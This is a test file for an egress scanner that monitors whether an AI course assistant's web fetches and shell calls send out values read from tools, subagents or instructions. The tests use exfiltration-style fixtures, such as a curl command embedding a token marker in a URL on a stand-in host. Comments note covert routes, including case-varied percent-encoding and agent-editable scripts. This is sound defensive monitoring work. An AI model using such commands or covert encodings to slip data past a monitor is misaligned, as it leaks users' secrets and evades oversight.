import { expect, test } from "bun:test"
import { Message, SystemPart, ToolCallPart } from "@opencode/ai/effect"
import type { SupportedProtocol } from "@opencode/jolli/gateway-config"
import { Session } from "@opencode/schema/session"
import { courseWireJson } from "../../../src/plugin/jolli/course-wire-json.js"
import {
  outletPayload,
  requestEvidence,
  scan,
  scanDelegated,
  scanSources,
} from "../../../src/plugin/jolli/course-egress-evidence.js"
import { alreadyWritten } from "../../../src/plugin/jolli/course-egress-written.js"
import { JolliEgressRuleStore } from "../../../src/plugin/jolli/egress-rule-store.js"
import { SessionModelRequest } from "../../../src/session/model-request.js"
import { SessionRemovedMedia } from "../../../src/session/removed-media.js"

const rules = JolliEgressRuleStore.bundled()!
const result = "TOKEN=Marker1001"
const declared = { student: ["Student question"], agent: [] }
const outlet = { action: "webfetch", sessionID: Session.ID.make("ses_shadow"), resources: ["https://example.test"] }

const wireFixtures: ReadonlyArray<readonly [SupportedProtocol, Record<string, unknown>]> = [
  [
    "anthropic",
    { messages: [{ role: "user", content: [{ type: "tool_result", content: [{ type: "text", text: result }] }] }] },
  ],
  ["openai", { input: [{ type: "function_call_output", output: [{ type: "input_text", text: result }] }] }],
  ["openai-compatible", { messages: [{ role: "tool", content: result }] }],
  [
    "google",
    { contents: [{ parts: [{ functionResponse: { name: "read", response: { name: "read", content: result } } }] }] },
  ],
]

test.each(wireFixtures)("matches text sent in %s tool output against actual fetch fields", (protocol, body) => {
  const evidence = requestEvidence(protocol, body, declared)
  const execution = { type: "fetch" as const, method: "POST", url: "https://example.test", headers: [] }
  const header = outletPayload({ ...outlet, execution: { ...execution, headers: [["x-fixture", "Marker1001"]] } })
  const requestBody = outletPayload({
    ...outlet,
    execution: { ...execution, body: new TextEncoder().encode("Marker1001") },
  })
  expect(scan(evidence, header, rules)).toBe("matched")
  expect(scan(evidence, requestBody, rules)).toBe("matched")
  expect(scan(evidence, outletPayload(outlet), rules)).toBe("no-match-in-request")
})

test.each(["google", "openai-compatible"] as const)("binds joined execute previews on %s", (protocol) => {
  const text = "Marker1881\nOutput truncated"
  const body =
    protocol === "google"
      ? { contents: [{ parts: [{ functionResponse: { name: "execute", response: { content: text } } }] }] }
      : { messages: [{ role: "tool", content: text }] }
  const call = { id: "script", name: "execute" }
  const messages = [
    Message.make({ role: "assistant", id: "msg_script", content: [ToolCallPart.make({ ...call, input: {} })] }),
    Message.tool({
      ...call,
      result: {
        type: "content",
        value: [
          { type: "text", text: "Marker1881" },
          { type: "text", text: "Output truncated" },
        ],
      },
    }),
  ]
  const evidence = requestEvidence(protocol, body, declared, messages)
  expect(evidence?.executions).toEqual([{ messageID: "msg_script", callID: "script", text }])
  expect(evidence?.incomplete).toBe(false)
  expect(requestEvidence(protocol, { messages: [], contents: [] }, declared, messages)?.untraced).toBe(true)
})

test("scans the full shell invocation and skips local programs and unsupported shells", () => {
  const evidence = requestEvidence("openai", { input: [] }, { ...declared, agent: [result] })
  const shell = { ...outlet, action: "external_directory", resources: ["*"] }
  const execution = { type: "shell" as const, program: "/bin/bash" }
  const run = (over: { command: string; program?: string; workdir?: string }) =>
    scan(evidence, outletPayload({ ...shell, execution: { ...execution, ...over } }), rules)
  // Engine 9 joins literal fragments of a readable fetch into one argument.
  expect(run({ command: "curl -q https://example.test/Mark'er1001'" })).toBe("matched")
  // Without -q curl reads its own config first, so the command is opaque and its fragments are not joined.
  const opaque = 'curl "https://example.test/Marker"1001'
  expect(run({ command: opaque })).toBe("unchecked")
  expect(run({ command: "printf Marker1001" })).toBe("not-outlet")
  expect(run({ command: opaque, program: "pwsh.exe" })).toBe("unchecked")
  // Engine 12 no longer reads project scripts or Git, which run files the agent can edit, and cmd supports only its known built-ins.
  for (const command of ["npm test", "cd app && npm run lint", "git status --short"])
    expect(run({ command })).toBe("unchecked")
  for (const program of ["/bin/zsh", "/bin/ksh", "pwsh.exe", "PowerShell.exe", "C:\\Windows\\System32\\cmd.exe"])
    expect(run({ command: "echo Marker1001", program })).toBe("not-outlet")
  expect(run({ command: "pwd", program: "cmd.exe" })).toBe("unchecked")
  expect(run({ command: "pwd", program: "unknown" })).toBe("unchecked")
})

test("checks the working directory the model gave a shell call with its command", () => {
  const evidence = requestEvidence("openai", { input: [] }, { ...declared, agent: [result] })
  const shell = { ...outlet, action: "external_directory", resources: ["*"] }
  const run = (workdir?: string) =>
    scan(
      evidence,
      outletPayload({ ...shell, execution: { type: "shell", program: "/bin/bash", command: "pwd", workdir } }),
      rules,
    )
  expect(run()).toBe("not-outlet")
  // Any explicit directory makes the call an outlet whose directory text is checked.
  expect(run("/srv/Marker1001")).toBe("matched")
  expect(run("/srv/project")).toBe("no-match-in-request")
  // A relative directory resolves against the process's own filesystem, so the call is opaque.
  expect(run("project")).toBe("unchecked")
})

test("keeps late matches and clean outlets available across large requests with tool images", () => {
  const payload = outletPayload({ ...outlet, resources: ["https://example.test/Marker1001"] })
  const body = {
    input: [
      ...Array.from({ length: 130 }, () => ({ type: "function_call_output", output: "x".repeat(300) })),
      {
        type: "function_call_output",
        output: [
          { type: "input_image", image_url: "data:image/png;base64,AAAA" },
          { type: "input_text", text: result },
        ],
      },
    ],
  }
  const evidence = requestEvidence("openai", body, declared)
  expect(scan(evidence, payload, rules)).toBe("matched")
  expect(scan(evidence, outletPayload(outlet), rules)).toBe("no-match-in-request")
  const typed = requestEvidence("openai", body, { student: [result], agent: [] })
  expect(scan(typed, payload, rules)).toBe("no-match-in-request")
})

test("reports known PDF attachments apart from unknown blocks and still checks their accompanying text", () => {
  const pdf = { type: "document", source: { type: "base64", media_type: "application/pdf", data: "JVBERg==" } }
  const message = (block: unknown) => ({
    messages: [{ role: "user", content: [{ type: "tool_result", content: [block] }] }],
  })
  const google = {
    contents: [
      {
        parts: [
          {
            functionResponse: {
              response: { content: "document" },
              parts: [{ inlineData: { mimeType: "application/pdf", data: "JVBERg==" } }],
            },
          },
        ],
      },
    ],
  }
  const compatible = {
    messages: [
      { role: "tool", content: [{ type: "file", file: { file_data: "data:application/pdf;base64,JVBERg==" } }] },
    ],
  }
  for (const evidence of [
    requestEvidence(
      "openai",
      {
        input: [
          {
            type: "function_call_output",
            output: [
              { type: "input_file", file_data: "data:application/pdf;base64,JVBERg==" },
              { type: "input_text", text: "PDF read successfully" },
            ],
          },
        ],
      },
      declared,
    ),
    requestEvidence("anthropic", message(pdf), declared),
    requestEvidence("google", google, declared),
    requestEvidence("openai-compatible", compatible, declared),
  ]) {
    expect(evidence?.media).toBe(true)
    expect(scan(evidence, outletPayload(outlet), rules)).toBe("no-match-in-request")
  }
  expect(scan(requestEvidence("anthropic", message({ type: "unknown" }), declared), outletPayload(outlet), rules)).toBe(
    "unchecked",
  )
})

test("large tool PDFs keep their type and accompanying tool text after wire projection", () => {
  const output = [
    { type: "input_file", file_data: "data:application/pdf;base64," + "Z".repeat(256 * 1024) },
    { type: "input_text", text: result },
  ]
  const body = courseWireJson(
    "openai",
    Buffer.from(JSON.stringify({ input: [{ type: "function_call_output", output }] })),
  )
  const evidence = body && requestEvidence("openai", body, declared)
  expect(evidence?.sources).toEqual([result])
  expect(evidence?.media).toBe(true)
  expect(scan(evidence, outletPayload(outlet), rules)).toBe("no-match-in-request")
  expect(scan(evidence, outletPayload({ ...outlet, resources: ["https://example.test/Marker1001"] }), rules)).toBe(
    "matched",
  )
})

test("large OpenAI tool images stay recognizable after wire projection", () => {
  const output = [
    { type: "input_image", image_url: "data:image/png;base64," + "Z".repeat(256 * 1024) },
    { type: "input_text", text: result },
  ]
  const body = courseWireJson(
    "openai",
    Buffer.from(JSON.stringify({ input: [{ type: "function_call_output", output }] })),
  )
  const evidence = body && requestEvidence("openai", body, declared)
  expect(evidence?.sources).toEqual([result])
  expect(evidence?.media).toBe(true)
  expect(scan(evidence, outletPayload(outlet), rules)).toBe("no-match-in-request")
})

test("keeps incomplete wire or outlet data visible in the result", () => {
  const body = {
    input: [
      { type: "function_call_output", output: result },
      { type: "function_call_output", output: "x".repeat(33 * 1024) },
      { type: "item_reference", id: "opaque" },
    ],
  }
  const evidence = requestEvidence("openai", body, declared)
  const matching = outletPayload({ ...outlet, resources: ["https://example.test/%4Darker1001"] })
  expect(scan(evidence, matching, rules)).toBe("matched-incomplete")
  expect(scan(evidence, outletPayload(outlet), rules)).toBe("unchecked")
  expect(
    scan(requestEvidence("openai", { ...body, previous_response_id: "previous" }, declared), matching, rules),
  ).toBe("unchecked")

  const binary = outletPayload({
    ...outlet,
    execution: { type: "fetch", method: "POST", url: "https://example.test", headers: [], body: Uint8Array.of(0xff) },
  })
  const complete = requestEvidence("openai", { input: [{ type: "function_call_output", output: result }] }, declared)
  expect(scan(complete, binary, rules)).toBe("unchecked")
  expect(
    scan(
      complete,
      outletPayload({
        ...outlet,
        execution: { type: "fetch", method: "POST", url: "https://example.test", headers: [], bodyOmitted: true },
      }),
      rules,
    ),
  ).toBe("unchecked")
})

test("matches only the returned child value and preserves both student exemptions after verifying the returned span", () => {
  const text = '<background-result kind="subagent">Marker1001</background-result>'
  const direct = requestEvidence("openai", { input: [] }, { ...declared, agent: [text] })!
  const payload = outletPayload({ ...outlet, resources: ["https://example.test/Marker1001"] })
  const tools = [result]
  expect(scan(direct, payload, rules)).toBe("unchecked")
  expect(scan({ ...direct, returned: [{ text, student: [], tools }] }, payload, rules)).toBe("matched")
  expect(scan({ ...direct, returned: [{ text, student: ["I typed Marker1001"], tools }] }, payload, rules)).toBe(
    "no-match-in-request",
  )
  expect(
    scan({ ...direct, student: ["I typed Marker1001"], returned: [{ text, student: [], tools }] }, payload, rules),
  ).toBe("no-match-in-request")
})

test("finds a tool's file that a protocol moved out of its result, and only the web search's own text", () => {
  const image = { type: "file" as const, mime: "image/png", uri: "data:image/png;base64,AAAA" }
  const tool = (name: string, value: ReadonlyArray<unknown>) =>
    Message.tool({ id: name, name, result: { type: "content", value } })
  const text = (value: string) => ({ type: "text", text: value })
  const evidence = (messages: Parameters<typeof requestEvidence>[3]) =>
    requestEvidence("google", { contents: [] }, declared, messages)
  expect(evidence([tool("read", [text("Image read successfully"), image])])?.media).toBe(true)
  const clean = evidence([
    tool("read", [text("https://example.test/read")]),
    tool("webfetch", [text("https://example.test/page")]),
    tool("websearch", [text("https://example.test/found")]),
    Message.tool({ id: "failed", name: "websearch", result: "https://example.test/failed", resultType: "error" }),
  ])
  expect(clean).toMatchObject({ media: false, removedMedia: false })
  expect(clean?.web).toEqual(["https://example.test/found"])
})

test("recognizes an address only as it was written, whatever surrounds it", () => {
  const known = (url: string, student: string, web: string[] = []) =>
    alreadyWritten(outletPayload({ ...outlet, execution: { type: "fetch", method: "GET", url, headers: [] } })!, {
      student: [student],
      web,
    })
  for (const [url, text] of [
    ["https://example.test/a", "See https://example.test/a."],
    ["https://example.test/a", "请看https://example.test/a，然后总结"],
    ["https://example.test/a", "(https://example.test/a) and **https://example.test/b**"],
    ["https://example.test/b", "(https://example.test/a) and **https://example.test/b**"],
    ["https://example.test/a", "See https://example.test/a#part"],
    ["https://example.test/a#part", "See https://example.test/a"],
    ["https://example.test/", "Open https://example.test"],
    ["https://example.test", "Open https://example.test/"],
    ["https://example.test/?q=notes", "Open https://example.test?q=notes"],
    ["https://Example.test:443/notes", "Open https://Example.test:443/notes"],
    ["https://example.test/排序", "Read https://example.test/排序"],
    ["https://example.test/%E6%8E%92%E5%BA%8F", "Read https://example.test/排序"],
    ["https://example.test/a_(b)", "[Page](https://example.test/a_(b))"],
    ["https://example.test/排序算法", "https://example.test/排序算法"],
    ["https://example.test/排序算法", "请看[课件](https://example.test/排序算法)！"],
    ["https://example.test/a_(b)", "请看[课件](https://example.test/a_(b))？"],
    ["https://example.test/notes", 'Read "https://example.test/notes"'],
    ["https://example.test/notes", "请阅读[课件](https://example.test/notes)并总结。"],
    // Any spelling the student used stays available, as does the form a browser would send.
    ["https://例子.中国/a", "Open https://例子.中国/a"],
    ["https://xn--fsqu00a.xn--fiqs8s/a", "Open https://例子.中国/a"],
    ["https://GitHub.com/x", "Open https://GitHub.com/x"],
    ["https://example.test?x=1", "Open https://example.test?x=1"],
    ["https://example.test/排序%20指南", "Open https://example.test/排序%20指南"],
    ["https://example.test:443/x", "Open https://example.test:443/x"],
    ["https://example.test/a%2Fb", "Open https://example.test/a%2Fb"],
    ["https://example.test/Who?", "Read https://example.test/Who?"],
    ["https://example.test/it's|b)c", "Read https://example.test/it's|b)c"],
    // Addresses written without spaces between them.
    ["https://example.test/b", "https://example.test/a,https://example.test/b"],
    ["https://example.test/b", "[a](https://example.test/a)[b](https://example.test/b)"],
    ["https://example.test/a", "|https://example.test/a|https://example.test/b|"],
    ["https://example.test/a", '{"url":"https://example.test/a","next":1}'],
    ["https://example.test/a", "打开“https://example.test/a”"],
    // Chinese punctuation can end an address or belong to it. Nothing in the text tells which, so both are recognized.
    ["https://example.test/复仇者4：终局之战", "https://example.test/复仇者4：终局之战"],
    ["https://example.test/复仇者4：终局之战", "[电影](https://example.test/复仇者4：终局之战)。"],
    ["https://example.test/电影（2019）", "打开https://example.test/电影（2019），谢谢"],
    ["https://example.test/a", "打开https://example.test/a，谢谢"],
    ["https://example.test/b", "先看https://example.test/a，再看https://example.test/b。谢谢"],
    ...["——", "～", "·", "＋", "→", "👉", "\u200b", "①", "²", "1️⃣", "#️⃣", "ℹ️", "🇨🇳"].map((mark) => [
      "https://example.test/a",
      `看https://example.test/a${mark}帮我总结`,
    ]),
    // Numbered addresses written without spaces between them.
    ...["a", "b"].flatMap((page) =>
      ["①https://example.test/a②https://example.test/b", "1️⃣https://example.test/a2️⃣https://example.test/b"].map(
        (list) => [`https://example.test/${page}`, `对比${list}`],
      ),
    ),
    ["https://example.test/b", "对比https://example.test/a和https://example.test/b"],
    // Percent-encoding has no case, whether the student or the model wrote it out.
    ["https://example.test/排", "Open https://example.test/%e6%8e%92"],
    ["https://example.test/%E6%8E%92", "Open https://example.test/%e6%8e%92"],
    ["https://example.test/%e6%8e%92", "Open https://example.test/排"],
    ["https://example.test/%e6%8E%92", "Open https://example.test/%e6%8E%92"],
  ])
    expect([url, text, known(url, text)]).toEqual([url, text, true])
  for (const [url, text] of [
    ["https://example.test/a?k=4821", "See https://example.test/a"],
    ["https://example.test/a", "See https://example.test/a?k=4821"],
    ["https://example.test/a", "See https://example.test/a/4821"],
    ["https://example.test/a", "See https://example.test/a.4821"],
    ["https://example.test/a", "See https://example.test/a-4821"],
    ["https://example.test/排", "https://example.test/排序算法"],
    ["https://example.test/", "https://example.test/课程?id=9"],
    ["https://example.test/A_(b", "https://example.test/A_(b)_c"],
    ["https://example.test/A_(b", "https://example.test/A_(b)"],
    ["https://example.test/A_(b", "[Page](https://example.test/A_(b))"],
    ["https://example.test/A_(b", "请看[课件](https://example.test/A_(b)！)"],
    ["https://example.test/a", "https://example.test/a|b"],
    ["https://example.test/a", 'https://example.test/a"b'],
    ["https://example.test/", "See https://example.test/a"],
    ["http://example.test/a", "See https://example.test/a"],
    ["https://4821.example.test/", "See https://example.test/"],
    ["https://example.test/a", "Nothing to see"],
    ["https://example.test/%FF", "See https://example.test/"],
    // A longer address never vouches for its beginning, whatever the next character is.
    ["https://example.test/s?q=", "See https://example.test/s?q=排序"],
    ["https://example.test/a", "See https://example.test/a的内容"],
    ["https://example.test/a", "See https://example.test/a'b"],
    ["https://example.test/a", "See https://example.test/a)b"],
    ["https://example.test/a", "See https://example.test/a|b"],
    ["https://example.test/排", "See https://example.test/排序"],
    // Nor does the prose after it, or an address that only decodes to the same text.
    ["https://example.test/x%20then%20compare%20it", "Open https://example.test/x then compare it with my notes"],
    ["https://example.test/a%252Fb", "Open https://example.test/a%2Fb"],
    // A free choice of case for each letter could carry a message.
    ["https://example.test/%e6%8E%92", "Open https://example.test/排"],
    ["https://example.test/a", `See https://example.test/a${"b".repeat(9000)}`],
    ["https://example.test/b", "See https://other.test/?u=https://example.test/b"],
    ["https://example.test/复仇", "https://example.test/复仇者4：终局之战"],
    ["https://example.test/a", "对比https://example.test/a和https://example.test/b"],
    ["https://example.test/a", "See https://example.test/a２"],
    ["https://example.test/二", "See https://example.test/二〇二四年"],
    ["https://example.test/cafe", "See https://example.test/cafe\u0301"],
    ["https://example.test/复仇者4：终局", "https://example.test/复仇者4：终局之战"],
  ])
    expect([url, text, known(url, text)]).toEqual([url, text, false])
  expect(known("https://example.test/a", "Search for it", ["## [A](https://example.test/a)\n\nText"])).toBe(true)
  expect(known("https://example.test/排", "Search for it", ["## [A](https://example.test/排序算法)"])).toBe(false)
  const original = "https://Example.test:443?q=notes"
  const written = { student: [original], web: [] }
  const request = (url: string) =>
    outletPayload({
      ...outlet,
      resources: [original],
      execution: { type: "fetch", method: "GET", url: new Request(url).url, headers: [], codeModeHTTP: true },
    })!
  expect(alreadyWritten(request(original), written)).toBe(true)
  expect(alreadyWritten(request(original + "2"), written)).toBe(false)
})

test("remembers a tool's file that a request no longer sends", () => {
  const file = (mime: string, size: number, name?: string) =>
    Message.tool({
      id: mime + size,
      name: "read",
      result: {
        type: "content",
        value: [{ type: "file", mime, name, uri: `data:${mime};base64,${"A".repeat(size)}` }],
      },
    })
  const capabilities = { tools: true, input: ["text", "image"], output: ["text"] }
  const evidence = (messages: ReturnType<typeof file>[], input = capabilities.input) =>
    requestEvidence(
      "google",
      { contents: [] },
      declared,
      SessionModelRequest.boundImages(SessionModelRequest.unsupportedParts(messages, { ...capabilities, input })),
    )
  const megabytes = 1024 * 1024
  // The oldest image makes room for the newest one.
  expect(evidence([file("image/png", 12 * megabytes), file("image/png", 14 * megabytes)])).toMatchObject({
    media: true,
    removedMedia: true,
  })
  // The stored file is gone, and its text stands in for it.
  const missing = Message.tool({
    id: "missing",
    name: "read",
    result: { type: "text", value: SessionRemovedMedia.unavailable("image/png", "a\nb.png") },
  })
  expect(evidence([missing])).toMatchObject({ media: false, removedMedia: true })
  // The session's model changed to one that cannot read PDFs.
  expect(evidence([file("application/pdf", 8)])).toMatchObject({ media: false, removedMedia: true })
  for (const mime of ["application/pdf", "image/png"])
    expect(evidence([file(mime, 8, "lecture\nnotes")], ["text"])).toMatchObject({ media: false, removedMedia: true })
})

test("only native attachment loss, not identical log text, leaves a request untraced", () => {
  const agent = [`Attached file: notes\n\n${SessionRemovedMedia.unavailable("text/plain", "notes")}`]
  for (const lostAttachment of [false, true])
    expect(requestEvidence("openai", { input: [] }, { ...declared, agent, lostAttachment })).toMatchObject({
      untraced: lostAttachment,
    })
  expect(requestEvidence("openai", { input: [] }, { ...declared, agent })?.untraced).toBe(false)
})

test("reads an instructions update whatever role the protocol gives it", () => {
  for (const protocol of ["openai", "anthropic"] as const) {
    const evidence = requestEvidence(protocol, { input: [], messages: [] }, declared, [Message.system(result)])
    expect(scan(evidence, outletPayload({ ...outlet, resources: ["https://example.test/Marker1001"] }), rules)).toBe(
      "matched",
    )
  }
})

test("reads the instructions a session starts with", () => {
  for (const protocol of ["openai", "openai-compatible", "anthropic", "google"] as const) {
    const evidence = (student: string[]) =>
      requestEvidence(
        protocol,
        { input: [], messages: [], contents: [] },
        { ...declared, student },
        [],
        [SystemPart.make("You are a course assistant."), SystemPart.make(`Instructions from AGENTS.md\n${result}`)],
      )
    const address = outletPayload({ ...outlet, resources: ["https://example.test/Marker1001"] })
    expect(scan(evidence([]), address, rules)).toBe("matched")
    expect(scan(evidence([]), outletPayload(outlet), rules)).toBe("no-match-in-request")
    // What the student typed is theirs to send.
    expect(scan(evidence(["Use Marker1001"]), address, rules)).toBe("no-match-in-request")
  }
})

test("still matches a subagent that read more values than one source may hold", () => {
  const step = scanSources(requestEvidence("openai", { input: [] }, declared)!, rules)
  const values = Array.from({ length: rules.maxValuesPerResult + 1 }, (_, index) => `TOKEN=Marker${100000 + index}`)
  const checked = scanDelegated(step, [{ student: [], sources: [values.join("\n")], incomplete: false }], rules)
  const address = (path: string) => outletPayload({ ...outlet, resources: [`https://example.test/${path}`] })
  expect(scan(checked, address("Marker100000"), rules)).toBe("matched-incomplete")
  expect(scan(checked, address("clean"), rules)).toBe("unchecked")
  // The outlet that was open before direct tools keeps its answer.
  expect(scan(checked, address("clean"), rules, true)).toBe("no-match-in-request")
})
